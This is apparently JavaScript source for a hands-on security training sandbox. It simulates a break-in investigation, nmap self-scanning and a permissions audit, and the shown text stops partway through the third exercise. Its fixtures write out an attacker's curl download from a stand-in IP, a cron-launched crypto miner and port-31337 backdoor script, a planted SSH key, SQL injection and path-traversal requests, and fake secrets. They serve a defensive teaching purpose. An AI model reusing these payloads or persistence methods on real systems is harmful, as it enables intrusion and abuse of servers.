/* ===================== Academy: security exercises =====================
   Three sandboxes where something is wrong and you find it and fix it, like a real security engineer:
     sec1  The break-in: read the logs, find the attacker, throw them out, close the holes they used
     sec2  Map your attack surface with nmap: what can the internet see, and close what it shouldn't
     sec3  Secrets and permissions: files anyone can read or change, root where it isn't needed, old access
   Everything is written in plain English. All names, people and addresses are made up (documentation IP ranges). */
{
  const { D, EX, out } = Sim.exKit;
  const ME = "198.51.100.7";          // your laptop's public address
  const ATT = "203.0.113.66";         // the attacker
  const SQLI = "198.51.100.23";       // the one who attacked the website
  const KALI = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK3vY8pQx2Lr7mWn0aTtFhZsQe9bXcV4uJ1oPdGk6yHs root@kali";
  const host = (w, n) => w.hosts[n];
  const anyFile = (h, name, re) => !!h && Object.keys(h.fs).some(p => Sim.basename(p) === name && h.fs[p].t === "f" && re.test(h.fs[p].c || ""));
  const unitOn = (h, n) => { const u = h && h.units && h.units[n]; return !!u && u.active === "active"; };
  // a small deterministic generator, so every sandbox gets the same logs
  const rng = seed => () => (seed = (seed * 1103515245 + 12345) % 2147483648) / 2147483648;
  const two = n => String(n).padStart(2, "0");
  const ts = (d, hh, mm, ss) => `Dec ${String(d).padStart(2)} ${two(hh)}:${two(mm)}:${two(ss)}`;
  const server = (w, name, o) => {
    const h = Sim.ensure.vm(w, name, { ip: o.ip, priv: o.priv, vnet: o.vnet, label: o.label });
    Sim.ensure.deployUser(w, h);
    if (o.ip) Sim.ensure.etcHosts(w, w.hosts.laptop, name, o.ip);
    return h;
  };
  const listen = (w, h, cmd, ports, o = {}) => Sim.spawn(w, h, { user: o.user || "root", cmd, listen: ports.map(p => ({ port: p, addr: o.addr || "0.0.0.0" })), cpu: o.cpu || 0.2, mem: o.mem || 1.5, banner: o.banner });
  const nodeUnit = (w, h, name, dir, port, user, desc) => {
    Sim.ensure.pkg(w, h, "nodejs");
    if (!FS.get(h, dir + "/server.js")) for (const [p, c] of Object.entries(Sim.catshopFiles())) FS.write(h, `${dir}/${p}`, c, { o: "deploy", g: "deploy" });
    const t = `[Unit]\nDescription=${desc}\nAfter=network.target\n\n[Service]\nUser=${user}\nWorkingDirectory=${dir}\nExecStart=/usr/bin/node ${dir}/server.js\nEnvironment=PORT=${port}\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n`;
    FS.write(h, `/etc/systemd/system/${name}.service`, t);
    const u = Sim.systemd.unit(h, name); u.loaded = Sim.hash(t); u.loadedText = t; u.enabled = true;
    Sim.systemd.start(w, h, name);
  };

  /* ================= sec1: the break-in ================= */
  const authLog = () => {
    const r = rng(42), L = [];
    const users = ["root", "admin", "support", "test", "oracle", "ubuntu", "postgres", "user", "ftp", "git"];
    L.push(`${ts(1, 17, 2, 11)} bank-web sshd[1102]: Accepted publickey for deploy from ${ME} port 50122 ssh2: ED25519 SHA256:dEvLaPtOpKeY0x9f2c`);
    L.push(`${ts(1, 17, 2, 11)} bank-web sshd[1102]: pam_unix(sshd:session): session opened for user deploy(uid=1000) by (uid=0)`);
    L.push(`${ts(1, 18, 40, 3)} bank-web sshd[1201]: Accepted password for support from 198.51.100.20 port 61022 ssh2`);
    for (let i = 0; i < 5; i++) L.push(`${ts(1, 23, 10 + i, Math.floor(r() * 60))} bank-web sshd[${1300 + i}]: Failed password for invalid user admin from 45.155.205.12 port ${40000 + Math.floor(r() * 9999)} ssh2`);
    for (let i = 0; i < 3; i++) L.push(`${ts(2, 1, 22 + i, Math.floor(r() * 60))} bank-web sshd[${1400 + i}]: Failed password for root from 92.118.39.40 port ${40000 + Math.floor(r() * 9999)} ssh2`);
    // the attack: 20 minutes of guessing from one address
    let pid = 2000;
    for (let m = 51; m < 72; m++) for (let k = 0; k < 6; k++) {
      const u = users[Math.floor(r() * users.length)], hh = 2 + Math.floor(m / 60), mm = m % 60;
      L.push(`${ts(2, hh, mm, Math.floor(r() * 60))} bank-web sshd[${pid++}]: Failed password for ${u === "root" || u === "support" ? "" : "invalid user "}${u} from ${ATT} port ${30000 + Math.floor(r() * 30000)} ssh2`);
    }
    L.push(`${ts(2, 3, 12, 7)} bank-web sshd[3109]: Accepted password for support from ${ATT} port 52144 ssh2`);
    L.push(`${ts(2, 3, 12, 7)} bank-web sshd[3109]: pam_unix(sshd:session): session opened for user support(uid=1001) by (uid=0)`);
    L.push(`${ts(2, 3, 14, 22)} bank-web sudo:  support : TTY=pts/1 ; PWD=/home/support ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash sysadmin`);
    L.push(`${ts(2, 3, 14, 22)} bank-web useradd[3121]: new user: name=sysadmin, UID=1003, GID=1003, home=/home/sysadmin, shell=/bin/bash, from=/dev/pts/1`);
    L.push(`${ts(2, 3, 14, 40)} bank-web sudo:  support : TTY=pts/1 ; PWD=/home/support ; USER=root ; COMMAND=/usr/sbin/usermod -aG sudo sysadmin`);
    L.push(`${ts(2, 3, 15, 2)} bank-web sudo:  support : TTY=pts/1 ; PWD=/home/support ; USER=root ; COMMAND=/usr/bin/curl -s -o /var/tmp/.cache/kswapd0 http://${ATT}/k`);
    L.push(`${ts(2, 3, 15, 30)} bank-web sudo:  support : TTY=pts/1 ; PWD=/home/support ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/sys-update`);
    L.push(`${ts(2, 3, 16, 1)} bank-web sudo:  support : TTY=pts/1 ; PWD=/home/support ; USER=root ; COMMAND=/usr/bin/tee -a /root/.ssh/authorized_keys`);
    L.push(`${ts(2, 3, 17, 45)} bank-web sshd[3109]: pam_unix(sshd:session): session closed for user support`);
    L.push(`${ts(2, 3, 41, 10)} bank-web sshd[3302]: Accepted publickey for sysadmin from ${ATT} port 52890 ssh2: ED25519 SHA256:Zm9yZW5zaWNzLWlzLWZ1bg`);
    L.push(`${ts(2, 3, 41, 10)} bank-web sshd[3302]: pam_unix(sshd:session): session opened for user sysadmin(uid=1003) by (uid=0)`);
    L.push(`${ts(2, 8, 58, 40)} bank-web sshd[3999]: Accepted publickey for deploy from ${ME} port 50388 ssh2: ED25519 SHA256:dEvLaPtOpKeY0x9f2c`);
    return L.join("\n") + "\n";
  };
  const accessLog = () => {
    const r = rng(7), L = [], ips = ["198.51.100.40", "198.51.100.41", "203.0.113.90", "192.0.2.15", "192.0.2.33", "198.51.100.77"];
    const pages = ["/", "/login", "/accounts", "/static/app.css", "/static/app.js", "/api/balance", "/api/transfers", "/help"];
    const ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36";
    const line = (ip, h, m, s, req, st, size, agent) => `${ip} - - [02/Dec/2026:${two(h)}:${two(m)}:${two(s)} +0000] "${req}" ${st} ${size} "-" "${agent}"`;
    for (let i = 0; i < 60; i++) { const ip = ips[Math.floor(r() * ips.length)]; L.push(line(ip, 7 + Math.floor(i / 20), (i * 3) % 60, Math.floor(r() * 60), `GET ${pages[Math.floor(r() * pages.length)]} HTTP/1.1`, 200, 512 + Math.floor(r() * 9000), ua)); }
    // a vulnerability scanner: lots of requests for files that don't exist
    for (const p of ["/.env", "/wp-login.php", "/phpmyadmin/", "/.git/config", "/admin/", "/backup.zip", "/server-status", "/config.php"]) L.push(line("185.220.101.4", 8, 2, Math.floor(r() * 60), `GET ${p} HTTP/1.1`, 404, 162, "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000)"));
    // SQL injection and path traversal: someone trying to read the database through the login form
    const sq = "sqlmap/1.8.2#stable (https://sqlmap.org)";
    L.push(line(SQLI, 8, 21, 4, "GET /login?user=admin'%20OR%20'1'='1&pass=x HTTP/1.1", 403, 162, sq));
    L.push(line(SQLI, 8, 21, 9, "GET /accounts?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1", 500, 89, sq));
    L.push(line(SQLI, 8, 21, 15, "GET /accounts?id=1;%20DROP%20TABLE%20transfers-- HTTP/1.1", 500, 89, sq));
    L.push(line(SQLI, 8, 22, 1, "GET /static/../../../../etc/passwd HTTP/1.1", 400, 157, sq));
    for (let i = 0; i < 20; i++) { const ip = ips[Math.floor(r() * ips.length)]; L.push(line(ip, 8, 30 + i, Math.floor(r() * 60), `GET ${pages[Math.floor(r() * pages.length)]} HTTP/1.1`, 200, 512 + Math.floor(r() * 9000), ua)); }
    return L.join("\n") + "\n";
  };
  EX({ id: "sec1", stage: 11, sec: true, tag: "S1", icon: "🛡", title: "Security: the break-in at Paw Bank", base: [],
    story: `Paw Bank's web server \`bank-web\` is acting strange: it's slow, and the night shift saw logins nobody recognises. You're the security engineer on call. Log in with \`ssh deploy@bank-web\` (you have sudo), read the logs, find out who got in and how, throw them out, and close every door they used. Work like a detective: **look first, then fix**, and write down what you find.`,
    why: "Real break-ins follow the same story: guess a weak password, become admin, hide a program, make it come back by itself, leave a spare key. Knowing the story tells you where to look.",
    note: "Sandbox ready. The incident is on bank-web: `ssh deploy@bank-web`. Start with the logs in /var/log.",
    extra(w) {
      Sim.ensure.home(w);
      const h = server(w, "bank-web", { ip: "203.0.113.50", priv: "10.30.1.10", vnet: "pawbank", label: "bank-web (Paw Bank)" });
      Sim.ensure.user(w, h, "support", { groups: ["sudo"], pw: "Summer2024!" });
      Sim.ensure.user(w, h, "sysadmin", { groups: ["sudo"] });
      Sim.ensure.user(w, h, "alice", {});
      Sim.ensure.authorize(w, h, "support", KALI); Sim.ensure.authorize(w, h, "sysadmin", KALI);
      FS.mkdir(h, "/root/.ssh", { m: 0o700 }); FS.append(h, "/root/.ssh/authorized_keys", KALI + "\n", { m: 0o600 });
      FS.write(h, "/var/log/auth.log", authLog(), { m: 0o640, g: "adm" });
      FS.write(h, "/var/log/nginx/access.log", accessLog(), { m: 0o640, o: "www-data", g: "adm" });
      // the web server itself
      listen(w, h, "nginx: master process /usr/sbin/nginx -g daemon on;", [80, 443]);
      // what the intruder left behind
      FS.mkdir(h, "/var/tmp/.cache", { m: 0o755 });
      Sim.writeElf(h, "/var/tmp/.cache/kswapd0", "miner"); Sim.writeElf(h, "/var/tmp/.cache/.sshd", "backdoor");
      FS.write(h, "/var/tmp/.cache/.update.sh", "#!/bin/sh\n# system update helper\npgrep -f kswapd0 >/dev/null || /var/tmp/.cache/kswapd0 -B -o pool.minexmr.example:4444 --donate-level 1\npgrep -f cache/.sshd >/dev/null || /var/tmp/.cache/.sshd -l 31337\n", { m: 0o755 });
      FS.write(h, "/etc/cron.d/sys-update", "# keep the system updated\nSHELL=/bin/sh\n*/2 * * * * root /var/tmp/.cache/.update.sh >/dev/null 2>&1\n");
      Sim.elf.miner({ w, h, user: "root" }, ["-B", "-o", "pool.minexmr.example:4444", "--donate-level", "1"], "/var/tmp/.cache/kswapd0");
      Sim.elf.backdoor({ w, h, user: "root" }, [], "/var/tmp/.cache/.sshd");
      // the intruder is still connected
      Sim.spawn(w, h, { user: "root", cmd: "sshd: sysadmin@pts/1", from: ATT, since: "2026-12-02 03:41", mem: 0.3 });
      Sim.spawn(w, h, { user: "sysadmin", cmd: "-bash", mem: 0.2 });
      // the firewall is on, but it lets anyone try SSH
      h.ufw = { on: true, in: "deny", rules: [{ action: "allow", ports: ["22"], label: "OpenSSH", from: "any" }, { action: "allow", ports: ["80"], label: "80/tcp", from: "any" }, { action: "allow", ports: ["443"], label: "443/tcp", from: "any" }] };
      h.secBrute = { ip: ATT };
    },
    drills: [
      D("s1-guess", "Reading logs", "Someone is guessing passwords on bank-web. Find the IP address with the most failed logins",
        "Every SSH login attempt is written to /var/log/auth.log. Failed ones say \"Failed password\". Pick out the IP addresses from those lines and count how often each appears.",
        "`sudo grep \"Failed password\" /var/log/auth.log | grep -oE \"from [0-9.]+\" | sort | uniq -c | sort -rn | head`",
        ["ssh deploy@bank-web", "sudo grep \"Failed password\" /var/log/auth.log | grep -oE \"from [0-9.]+\" | sort | uniq -c | sort -rn | head", "exit"],
        (w, H) => out(H, /Failed|lastb/, new RegExp(ATT.replace(/\./g, "\\.")), "bank-web"), "s1-logs"),
      D("s1-in", "Reading logs", "Did they get in? Find the account the attacker logged in to successfully",
        "A successful login says \"Accepted\" in auth.log. Look for Accepted lines that come from the attacker's address.",
        "`sudo grep Accepted /var/log/auth.log` (or `last`)",
        ["ssh deploy@bank-web", "sudo grep Accepted /var/log/auth.log", "exit"],
        (w, H) => out(H, /Accepted|^last\b|sudo last\b/, /support[^\n]*203\.0\.113\.66|203\.0\.113\.66[^\n]*support/, "bank-web"), "s1-logs"),
      D("s1-sudo", "Reading logs", "Find out what the attacker did as administrator: list the commands they ran with sudo",
        "Every sudo command is logged with the word COMMAND= and the user who ran it. Filter auth.log for the hacked account's sudo lines.",
        "`sudo grep \"sudo:\" /var/log/auth.log | grep support`",
        ["ssh deploy@bank-web", "sudo grep \"sudo:\" /var/log/auth.log | grep support", "exit"],
        (w, H) => out(H, /sudo|COMMAND/, /COMMAND=\/usr\/sbin\/useradd/, "bank-web"), "s0-perms-procs"),
      D("s1-online", "Live sessions", "Is the intruder still connected right now? List who is logged in",
        "Two short commands show the people logged in at this moment, with where they came from.",
        "`who` or `w`",
        ["ssh deploy@bank-web", "who", "exit"],
        (w, H) => out(H, /^(sudo\s+)?(who|w)\b/, /sysadmin/, "bank-web"), "s1-harden"),
      D("s1-cpu", "Processes", "The server is slow. Find the program that is eating the CPU",
        "List every process sorted by CPU use, busiest first. Odd names in odd folders (like /var/tmp) are a red flag: real system programs live in /usr.",
        "`ps aux --sort=-%cpu | head`",
        ["ssh deploy@bank-web", "ps aux --sort=-%cpu | head", "exit"],
        (w, H) => out(H, /\b(ps|top|pgrep)\b/, /kswapd0/, "bank-web"), "s1-perf"),
      D("s1-port", "Processes", "Find the hidden program waiting for connections on an unusual port",
        "Ask which programs are listening, with their process names (that needs sudo). Ports 22, 80 and 443 are expected here; anything else needs a good reason.",
        "`sudo ss -tlnp`",
        ["ssh deploy@bank-web", "sudo ss -tlnp", "exit"],
        (w, H) => out(H, /\b(ss|netstat|lsof)\b/, /31337/, "bank-web"), "s2-listening"),
      D("s1-cron", "Persistence", "Find the scheduled job that keeps starting the attacker's programs again",
        "Attackers make their programs come back after you kill them. Scheduled jobs live in /etc/cron.d, /etc/crontab and each user's crontab.",
        "`ls /etc/cron.d`, then `cat` the file that doesn't belong. Also try `sudo crontab -l -u root`",
        ["ssh deploy@bank-web", "ls /etc/cron.d", "cat /etc/cron.d/sys-update", "exit"],
        (w, H) => out(H, /cron/, /\.update\.sh/, "bank-web"), "s1-cron"),
      D("s1-clean", "Clean up", "Remove the attacker's programs for good: delete the scheduled job first, then stop both programs, then delete their hidden folder",
        "Order matters. If you kill the programs first, the scheduled job starts them again within two minutes. Remove the job, then kill, then delete /var/tmp/.cache.",
        "`sudo rm /etc/cron.d/sys-update`, `sudo pkill -f /var/tmp/.cache/`, `sudo rm -rf /var/tmp/.cache`",
        ["ssh deploy@bank-web", "sudo rm /etc/cron.d/sys-update", "sudo pkill -f /var/tmp/.cache/", "sudo rm -rf /var/tmp/.cache", "ps aux --sort=-%cpu | head -5", "exit"],
        w => { const h = host(w, "bank-web"); return !!h && !h.procs.some(p => p.sec) && !FS.get(h, "/var/tmp/.cache") && !(FS.read(h, "/etc/cron.d/sys-update") || "").includes(".cache"); }, "s1-cron"),
      D("s1-kick", "Accounts", "Throw the intruder out: end the sysadmin session and delete the fake sysadmin account, home folder included",
        "First stop every process the account owns (that ends its session), then delete the user together with its home folder, so its key goes too.",
        "`sudo pkill -KILL -u sysadmin`, then `sudo deluser --remove-home sysadmin`",
        ["ssh deploy@bank-web", "sudo pkill -KILL -u sysadmin", "sudo pkill -f 'sshd: sysadmin'", "sudo deluser --remove-home sysadmin", "who", "exit"],
        w => { const h = host(w, "bank-web"); return !!h && !h.users.sysadmin && !h.procs.some(p => /sysadmin/.test(p.cmd || "") || p.user === "sysadmin"); }, "s1-harden"),
      D("s1-keys", "Accounts", "The attacker left their SSH key (it ends in `root@kali`) in more than one place. Remove it everywhere",
        "SSH keys that are allowed to log in live in each account's ~/.ssh/authorized_keys, root's too. Search all of them for the attacker's key, then delete that line.",
        "`sudo grep -r \"root@kali\" /root /home`, then `sudo sed -i '/root@kali/d' FILE` for each file it finds",
        ["ssh deploy@bank-web", "sudo grep -r \"root@kali\" /root /home", "sudo sed -i '/root@kali/d' /root/.ssh/authorized_keys", "sudo sed -i '/root@kali/d' /home/support/.ssh/authorized_keys", "sudo rm -rf /home/sysadmin", "sudo grep -r \"root@kali\" /root /home", "exit"],
        w => !anyFile(host(w, "bank-web"), "authorized_keys", /root@kali/), "s1-keys"),
      D("s1-support", "Accounts", "The support account had a weak password and admin rights. Lock its password and take away its admin rights",
        "Locking a password stops password logins for that account. Admin rights come from being in the sudo group.",
        "`sudo passwd -l support`, then `sudo deluser support sudo` (or `sudo gpasswd -d support sudo`)",
        ["ssh deploy@bank-web", "sudo passwd -l support", "sudo gpasswd -d support sudo", "groups support", "exit"],
        w => { const u = (host(w, "bank-web") || { users: {} }).users.support; return !!u && u.pw === null && !u.groups.includes("sudo"); }, "s1-harden"),
      D("s1-block", "Firewall", "Block the attacker's IP address on the firewall, without locking yourself out",
        "The firewall reads its rules from the top and uses the FIRST one that matches. A deny added at the bottom comes after \"allow SSH from anywhere\", so it never matches. Put the deny at the top.",
        "`sudo ufw insert 1 deny from 203.0.113.66`, then `sudo ufw status numbered`. Already added it at the bottom? `sudo ufw delete deny from 203.0.113.66` first",
        ["ssh deploy@bank-web", "sudo ufw insert 1 deny from 203.0.113.66", "sudo ufw status numbered", "exit"],
        w => { const h = host(w, "bank-web"); return !!h && h.ufw.on && !Sim.fw.allows(h, 22, ATT) && Sim.fw.allows(h, 22, ME) && Sim.fw.allows(h, 443, ME); }, "s1-harden"),
      D("s1-nopass", "SSH", "Stop password guessing for good: allow SSH logins with keys only",
        "Turn off password logins in the SSH server's settings. Ubuntu also reads extra files in /etc/ssh/sshd_config.d, and the first value it finds wins, so check the real result.",
        "Set `PasswordAuthentication no` in `/etc/ssh/sshd_config` AND in `/etc/ssh/sshd_config.d/50-cloud-init.conf`, then `sudo sshd -t && sudo systemctl reload ssh`, and check with `sudo sshd -T | grep -i passwordauth`",
        ["ssh deploy@bank-web", "sudo sed -i 's/^#\\?PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config", "echo 'PasswordAuthentication no' | sudo tee /etc/ssh/sshd_config.d/50-cloud-init.conf", "sudo sshd -t", "sudo systemctl reload ssh", "sudo sshd -T | grep -i passwordauth", "exit"],
        w => { const h = host(w, "bank-web"); return !!h && /^no$/i.test(Sim.sshd.eff(h).passwordauthentication || ""); }, "s1-harden"),
      D("s1-web", "Web attacks", "The website was attacked too. In the web server's access log, find the IP address that tried SQL injection (sneaking database commands into the address bar)",
        "SQL injection requests contain database words like UNION, SELECT or DROP, or a quote mark. Search the access log for them, ignoring upper/lower case.",
        "`sudo grep -iE \"union|select|drop\" /var/log/nginx/access.log`",
        ["ssh deploy@bank-web", "sudo grep -iE \"union|select|drop\" /var/log/nginx/access.log", "exit"],
        (w, H) => out(H, /access\.log/, /198\.51\.100\.23/, "bank-web"), "s0-text"),
      D("s1-scanner", "Web attacks", "Another address requested lots of pages that don't exist (like /.env and /.git/config): a vulnerability scanner. Find it by counting 404 errors per IP",
        "In the access log, field 9 is the status code and field 1 is the IP. Keep the 404 lines, print the IP, then count.",
        "`sudo awk '$9 == 404 {print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn`",
        ["ssh deploy@bank-web", "sudo awk '$9 == 404 {print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn", "exit"],
        (w, H) => out(H, /access\.log/, /185\.220\.101\.4/, "bank-web"), "s0-text")
    ] });

  /* ================= sec2: map your attack surface with nmap ================= */
  EX({ id: "sec2", stage: 11, sec: true, tag: "S2", icon: "🛡", title: "Security: scan your own network with nmap", base: [],
    story: `Attackers start by scanning: they knock on every port to see what answers. Do it to yourself first. Paw Bank has \`edge-web\` (the public website), \`ledger-db\` (the database) and a backup machine somewhere on the private network \`10.40.1.0/24\`. Scan them with **nmap**, find everything the internet can reach that it shouldn't, and close it. You can log in to each one as \`deploy\`. **Only ever scan machines you own or have written permission to test.**`,
    why: "You can't protect what you don't know is open. A regular scan of your own servers finds forgotten admin panels and databases before attackers do.",
    note: "Sandbox ready. Try `nmap edge-web` from your laptop.",
    extra(w) {
      Sim.ensure.home(w);
      const web = server(w, "edge-web", { ip: "203.0.113.60", priv: "10.40.1.10", vnet: "pawbank-prod", label: "edge-web (website)" });
      listen(w, web, "nginx: master process /usr/sbin/nginx -g daemon on;", [80, 443]);
      nodeUnit(w, web, "old-admin", "/opt/old-admin", 8080, "deploy", "Old admin panel (from the 2024 migration)");
      listen(w, web, "/usr/bin/prometheus-node-exporter", [9100], { user: "prometheus", banner: { svc: "http", ver: "Prometheus node exporter (Go)" } });
      const db = server(w, "ledger-db", { ip: "203.0.113.61", priv: "10.40.1.20", vnet: "pawbank-prod", label: "ledger-db (database)" });
      listen(w, db, "/usr/lib/postgresql/16/bin/postgres -D /var/lib/postgresql/16/main", [5432], { user: "postgres" });
      listen(w, db, "/usr/bin/redis-server *:6379", [6379], { user: "redis" });
      nodeUnit(w, db, "dbadmin", "/opt/dbadmin", 15432, "deploy", "Database admin web tool");
      const bk = server(w, "ledger-backup", { priv: "10.40.1.30", vnet: "pawbank-prod", label: "ledger-backup (private)" });
      listen(w, bk, "/usr/bin/rsync --daemon --no-detach", [873]);
      Sim.ensure.etcHosts(w, web, "ledger-db", "10.40.1.20"); Sim.ensure.etcHosts(w, web, "ledger-backup", "10.40.1.30");
    },
    drills: [
      D("s2-first", "Scanning", "Scan edge-web from your laptop and see which ports are open",
        "nmap with just a name checks the 1,000 most common ports and tells you which ones answer.",
        "`nmap edge-web`",
        ["nmap edge-web"], (w, H) => out(H, /^nmap\b(?!.*-sn)/, /(\d+)\/tcp\s+open/, "laptop"), "s2-listening"),
      D("s2-versions", "Scanning", "Find out which program and version answers on each of edge-web's open ports",
        "Knowing the software and version tells you what an attacker would look up vulnerabilities for. There's an option for version detection.",
        "`nmap -sV edge-web`",
        ["nmap -sV edge-web"], (w, H) => out(H, /^nmap\b.*-sV/, /OpenSSH/), "s2-listening"),
      D("s2-all", "Scanning", "The normal scan only checks 1,000 ports. Scan ALL 65,535 ports on ledger-db and find the one it missed",
        "Attackers scan everything. There's a port option that means \"every port\".",
        "`nmap -p- ledger-db`",
        ["nmap -p- ledger-db"], (w, H) => out(H, /^nmap\b.*-p\s*-(\s|$)/, /15432\/tcp\s+open/), "s2-listening"),
      D("s2-sweep", "Scanning", "Find every machine on the private network 10.40.1.0/24. You can only reach it from inside, so scan from edge-web",
        "A ping scan only asks \"who is there?\" without checking ports. Private addresses (10.x) aren't reachable from the internet, so log in to edge-web first.",
        "`ssh deploy@edge-web`, then `nmap -sn 10.40.1.0/24`",
        ["ssh deploy@edge-web", "nmap -sn 10.40.1.0/24", "exit"], (w, H) => out(H, /nmap\b.*-sn/, /10\.40\.1\.30/, "edge-web"), "s2-subnets"),
      D("s2-dbfw", "Firewall", "ledger-db shows Postgres, Redis and an admin tool to the whole internet. Turn on its firewall so that only SSH is open to the world and Postgres (5432) only accepts edge-web (10.40.1.10)",
        "Allow SSH first (or you lock yourself out), then allow Postgres only from edge-web's private address, then switch the firewall on. Everything you didn't allow is blocked.",
        "`sudo ufw allow OpenSSH`, `sudo ufw allow from 10.40.1.10 to any port 5432`, `sudo ufw enable`",
        ["ssh deploy@ledger-db", "sudo ufw allow OpenSSH", "sudo ufw allow from 10.40.1.10 to any port 5432", "sudo ufw enable", "y", "sudo ufw status", "exit"],
        w => { const h = host(w, "ledger-db"); return !!h && h.ufw.on && Sim.fw.allows(h, 22, ME) && !Sim.fw.allows(h, 5432, ME) && Sim.fw.allows(h, 5432, "10.40.1.10") && !Sim.fw.allows(h, 6379, ME) && !Sim.fw.allows(h, 15432, ME); }, "s2-subnets"),
      D("s2-dbadmin", "Services", "Nobody uses the database admin tool on ledger-db any more. Stop it, and make sure it doesn't start again after a reboot",
        "It runs as a systemd service. One command can stop it now AND disable it for the next boot.",
        "`sudo systemctl disable --now dbadmin`",
        ["ssh deploy@ledger-db", "sudo systemctl disable --now dbadmin", "systemctl is-enabled dbadmin", "exit"],
        w => { const h = host(w, "ledger-db"); return !!h && !unitOn(h, "dbadmin") && !(h.units.dbadmin || {}).enabled; }, "s1-systemd"),
      D("s2-webfw", "Firewall", "edge-web also shows an old admin panel (8080) and server metrics (9100) to everyone. Turn on its firewall so the internet only reaches SSH, HTTP and HTTPS",
        "Allow exactly the three things a public website needs, then enable the firewall. The default rule blocks everything else.",
        "`sudo ufw allow OpenSSH`, `sudo ufw allow 80/tcp`, `sudo ufw allow 443/tcp`, `sudo ufw enable`",
        ["ssh deploy@edge-web", "sudo ufw allow OpenSSH", "sudo ufw allow 80/tcp", "sudo ufw allow 443/tcp", "sudo ufw enable", "y", "exit"],
        w => { const h = host(w, "edge-web"); return !!h && h.ufw.on && [22, 80, 443].every(p => Sim.fw.allows(h, p, ME)) && !Sim.fw.allows(h, 8080, ME) && !Sim.fw.allows(h, 9100, ME); }, "s1-harden"),
      D("s2-verify", "Scanning", "Check your work from the outside: scan ledger-db again from your laptop. Postgres must now show as filtered (blocked)",
        "Always prove a fix the way an attacker would see it. \"filtered\" means the firewall drops the knock; \"closed\" means nothing listens.",
        "`nmap -p 22,5432,6379,15432 ledger-db` (after the firewall challenge)",
        ["ssh deploy@ledger-db", "sudo ufw allow OpenSSH", "sudo ufw allow from 10.40.1.10 to any port 5432", "sudo ufw enable", "y", "exit", "nmap -p 22,5432,6379,15432 ledger-db"],
        (w, H) => out(H, /^nmap\b.*ledger-db|^nmap\b.*203\.0\.113\.61/, /5432\/tcp\s+filtered/, "laptop"), "s2-subnets")
    ] });

  /* ================= sec3: secrets and permissions ================= */
  EX({ id: "sec3", stage: 11, sec: true, tag: "S3", icon: "🛡", title: "Security: secrets, permissions and old access", base: [],
    story: `An auditor is coming to check \`bank-app\`, the server that runs Paw Bank's app. Before they arrive, find and fix the risky things: secret files anyone can read, a script anyone can change that runs as root, programs with too much power, a password left in a history file, an app running as root, and a former employee who can still log in. Log in with \`ssh deploy@bank-app\`. Fix each problem the **smallest safe way**.`,
    why: "Most breaches don't need clever hacking: they use a readable password file, a writable root script or an account nobody removed. These checks are the boring work that stops them.",
    note: "Sandbox ready. `ssh deploy@bank-app` and start with `ls -la /srv/bank`.",
    extra(w) {
      Sim.ensure.home(w);
      const h = server(w, "bank-app", { ip: "203.0.113.70", priv: "10.30.2.10", vnet: "pawbank", label: "bank-app (app server)" });
      Sim.addUser(w, h, "bank", { shell: "/usr/sbin/nologin", noHome: true }); h.users.bank.home = "/srv/bank";
      Sim.ensure.user(w, h, "alex", { groups: ["sudo"] }); Sim.ensure.authorize(w, h, "alex", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIM2xAlexOldLaptopKeyNotRemoved0x1b7 alex@old-laptop");
      FS.mkdir(h, "/srv/bank", { o: "deploy", g: "deploy", m: 0o755 });
      FS.write(h, "/srv/bank/.env", "# Paw Bank app settings\nDB_HOST=10.30.2.20\nDB_USER=bank\nDB_PASSWORD=Purr-Vault-2026!\nPAYMENTS_API_KEY=pk_live_sim_7Hq2Lx9Rw4\n", { o: "deploy", g: "deploy", m: 0o644 });
      FS.write(h, "/srv/bank/README.txt", "Settings are in .env (never commit it).\n", { o: "deploy", g: "deploy", m: 0o644 });
      FS.write(h, "/home/deploy/.ssh/id_ed25519", "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\nQyNTUxOQAAACBzaW11bGF0ZWQtcHJpdmF0ZS1rZXktZm9yLWV4ZXJjaXNlcw==\n-----END OPENSSH PRIVATE KEY-----\n", { o: "deploy", g: "deploy", m: 0o644 });
      FS.write(h, "/home/deploy/.bash_history", "cd /srv/bank\nls -la\npsql \"postgres://bank:Purr-Vault-2026!@10.30.2.20/bank\" -c 'select count(*) from accounts'\nsudo systemctl restart bank\ntail -f /var/log/syslog\n", { o: "deploy", g: "deploy", m: 0o600 });
      FS.mkdir(h, "/opt/scripts", { o: "deploy", g: "deploy", m: 0o755 });
      FS.write(h, "/opt/scripts/nightly-report.sh", "#!/bin/sh\n# nightly report, runs as root from /etc/cron.d/nightly-report\ndate >> /var/log/nightly-report.log\n", { o: "deploy", g: "deploy", m: 0o777 });
      FS.write(h, "/etc/cron.d/nightly-report", "# nightly report\n0 2 * * * root /opt/scripts/nightly-report.sh\n");
      for (const p of ["/usr/bin/passwd", "/usr/bin/sudo", "/usr/bin/su", "/usr/bin/mount"]) FS.write(h, p, "ELF", { m: 0o4755 });
      FS.write(h, "/usr/local/bin/backup-helper", "ELF", { m: 0o4755 });
      nodeUnit(w, h, "bank", "/opt/bank", 3000, "root", "Paw Bank app");
    },
    drills: [
      D("s3-look", "Permissions", "Check who is allowed to read the app's secret settings file `/srv/bank/.env`",
        "The long listing shows permissions as rwx letters for owner, group and everyone else. Look at the last three letters: that's what EVERY user on the server can do.",
        "`ls -la /srv/bank`",
        ["ssh deploy@bank-app", "ls -la /srv/bank", "exit"], (w, H) => out(H, /\bls\b.*-\w*l|stat\b/, /-rw-r--r--[^\n]*\.env/, "bank-app"), "s0-perms-procs"),
      D("s3-env", "Permissions", "Fix it: `.env` should belong to the app's own account `bank`, and nobody else may read it",
        "Change the owner to bank, then set permissions so only the owner can read and write (600: owner rw, group nothing, others nothing).",
        "`sudo chown bank:bank /srv/bank/.env`, then `sudo chmod 600 /srv/bank/.env`",
